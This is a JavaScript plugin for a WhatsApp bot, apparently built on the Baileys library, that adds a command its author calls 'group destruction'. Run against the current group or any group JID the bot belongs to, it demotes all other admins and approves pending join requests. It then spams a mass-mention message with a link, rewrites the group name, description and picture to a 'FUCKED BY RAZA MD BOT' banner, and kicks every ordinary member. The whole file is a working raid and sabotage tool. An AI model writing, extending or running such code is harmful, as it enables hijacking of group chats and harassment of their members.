import { getDb, saveDb } from '../database/index.js'

const DB_KEY = 'fuckgc_settings'

// 🚀 YOUR NEW CUSTOM DEFAULTS
const CUSTOM_DEFAULT = '• 𝐹𝑈𝐶𝛫𝛯𝐷 𝐵𝑌 𝑅𝛥𝛧𝛥 𝛭𝐷 𝐵𝛩𝑇 " 💀🔥'

function toSmallCaps(text) {
  const map = {
    a: '\u1D00', b: '\u0299', c: '\u1D04', d: '\u1D05', e: '\u1D07',
    f: '\u0493', g: '\u0262', h: '\u029C', i: '\u026A', j: '\u1D0A',
    k: '\u1D0B', l: '\u029F', m: '\u1D0D', n: '\u0274', o: '\u1D0F',
    p: '\u1D18', q: '\u01FA', r: '\u0280', s: 's', t: '\u1D1B',
    u: '\u1D1C', v: '\u1D20', w: '\u1D21', x: 'x', y: '\u028F',
    z: '\u1D22'
  }
  return String(text || '').toLowerCase().split('').map(c => map[c] || c).join('')
}

async function loadSettings() {
  // 🚀 Set to your custom text by default
  return await getDb(DB_KEY, { 
    name: CUSTOM_DEFAULT, 
    desc: CUSTOM_DEFAULT, 
    dp: '', 
    link: '', 
    firstmsg: CUSTOM_DEFAULT, 
    lastmsg: CUSTOM_DEFAULT 
  })
}

async function saveSettings(data) {
  await saveDb(DB_KEY, data)
}

export default {
  command: ['fuckgc', 'setfuckgc'],
  category: 'owner',
  description: 'Configure and execute group destruction',

  async run({ sock, message, args, isOwner }) {
    const chatJid = message.key.remoteJid
    if (!chatJid) return

    const reply = (text) => sock.sendMessage(chatJid, { text }, { quoted: message })
    
    const body = message.message?.conversation || message.message?.extendedTextMessage?.text || ''
    const command = body.slice(1).split(' ')[0].toLowerCase()

    // ==========================================
    // 1. SETTINGS CONFIGURATION
    // ==========================================
    if (command === 'setfuckgc' || (command === 'fuckgc' && args[0]?.toLowerCase() === 'set')) {
      if (!isOwner) return reply(`❌ *${toSmallCaps('owner only')}*`)

      const offset = command === 'setfuckgc' ? 0 : 1
      const type = args[offset]?.toLowerCase()
      const value = args.slice(offset + 1).join(' ').trim()
      const data = await loadSettings()

      if (!type) {
        return reply(
          `⚙️ *${toSmallCaps('fuckgc settings')}*\n\n` +
          `• .setfuckgc name <ᴛᴇxᴛ>\n` +
          `• .setfuckgc desc <ᴛᴇxᴛ>\n` +
          `• .setfuckgc dp <ᴜʀʟ>\n` +
          `• .setfuckgc link <ᴜʀʟ>\n` +
          `• .setfuckgc firstmsg <ᴛᴇxᴛ>\n` +
          `• .setfuckgc lastmsg <ᴛᴇxᴛ>`
        )
      }

      if (!value) return reply(`❌ *${toSmallCaps('give value')}*`)

      if (['name', 'desc', 'dp', 'link', 'firstmsg', 'lastmsg'].includes(type)) {
        data[type] = value
      } else {
        return reply(`❌ *${toSmallCaps('invalid type')}*`)
      }

      await saveSettings(data)
      return reply(`✅ *${toSmallCaps(`${type} saved`)}*`)
    }

    // ==========================================
    // 2. EXECUTE DESTRUCTION
    // ==========================================
    if (command === 'fuckgc') {
      if (!isOwner) return reply(`❌ *${toSmallCaps('owner only')}*`)

      let targetJid = chatJid
      const targetArg = String(args[0] || '').trim()

      if (targetArg && targetArg.endsWith('@g.us')) {
        targetJid = targetArg
      }

      if (!targetJid.endsWith('@g.us')) {
        return reply(`❌ *${toSmallCaps('please provide a valid group jid or use this command inside a group')}*`)
      }

      const checkGroup = await sock.groupMetadata(targetJid).catch(() => null)
      if (!checkGroup) {
        return reply(`❌ *${toSmallCaps('bot is not in that group or invalid jid')}*`)
      }

      const settings = await loadSettings()
      const botId = sock.user.id.split(':')[0] + '@s.whatsapp.net'

      await reply(`💥 *${toSmallCaps(`executing fuckgc on ${targetJid}...`)}*`)

      ;(async () => {
        try {
          // 1. Demote all Admins (except bot)
          let admins = checkGroup.participants
            .filter(p => p.admin && p.id !== botId && p.phoneNumber !== botId)
            .map(p => p.id)

          if (admins.length > 0) {
            await sock.groupParticipantsUpdate(targetJid, admins, 'demote').catch(() => {})
          }
          await new Promise(r => setTimeout(r, 2000))

          // 2. Approve all pending requests
          try {
            const requests = await sock.groupRequestParticipantsList(targetJid)
            if (requests.length) {
              const ids = requests.map(v => v.jid || v.id)
              await sock.groupRequestParticipantsUpdate(targetJid, ids, "approve")
            }
          } catch (e) {}
          await new Promise(r => setTimeout(r, 2000))

          // 3. Send first message (mention everyone)
          let mentions = []
          try {
            const updatedGroup = await sock.groupMetadata(targetJid)
            mentions = updatedGroup.participants.map(p => p.id)
          } catch {}

          const firstText = `${settings.link || ''}\n${settings.firstmsg || ''}`.trim()
          if (firstText.length > 0) {
            await sock.sendMessage(targetJid, { text: firstText, mentions })
          }
          await new Promise(r => setTimeout(r, 1500))

          // 4. Change Group Name
          if (settings.name && settings.name.trim()) {
            await sock.groupUpdateSubject(targetJid, settings.name).catch(() => {})
          }
          await new Promise(r => setTimeout(r, 1500))

          // 5. Change Group Description
          if (settings.desc && settings.desc.trim()) {
            await sock.groupUpdateDescription(targetJid, settings.desc).catch(() => {})
          }
          await new Promise(r => setTimeout(r, 1500))

          // 6. Change Group DP
          if (settings.dp && settings.dp.trim()) {
            try {
              const res = await fetch(settings.dp)
              if (res.ok) {
                const buffer = Buffer.from(await res.arrayBuffer())
                await sock.updateProfilePicture(targetJid, buffer)
              }
            } catch (e) {
              console.log('[FUCKGC] DP Error:', e.message)
            }
          }
          await new Promise(r => setTimeout(r, 2000))

          // 7. Kick all normal members
          const finalGroup = await sock.groupMetadata(targetJid)
          const users = finalGroup.participants
            .filter(p => !p.admin && p.id !== botId && p.phoneNumber !== botId)
            .map(p => p.id)

          if (users.length) {
            await sock.groupParticipantsUpdate(targetJid, users, "remove").catch(() => {})
          }

          // 8. Send final message
          if (settings.lastmsg && settings.lastmsg.trim()) {
            await sock.sendMessage(targetJid, { text: settings.lastmsg })
          }

          // 9. Notify owner
          if (chatJid !== targetJid) {
            await sock.sendMessage(chatJid, { text: `✅ *${toSmallCaps('fuckgc completed successfully')}*` })
          }

        } catch (err) {
          console.error('[FUCKGC ERROR]:', err)
          await sock.sendMessage(chatJid, { text: `❌ *${toSmallCaps('an error occurred during destruction')}*` })
        }
      })()
    }
  }
}
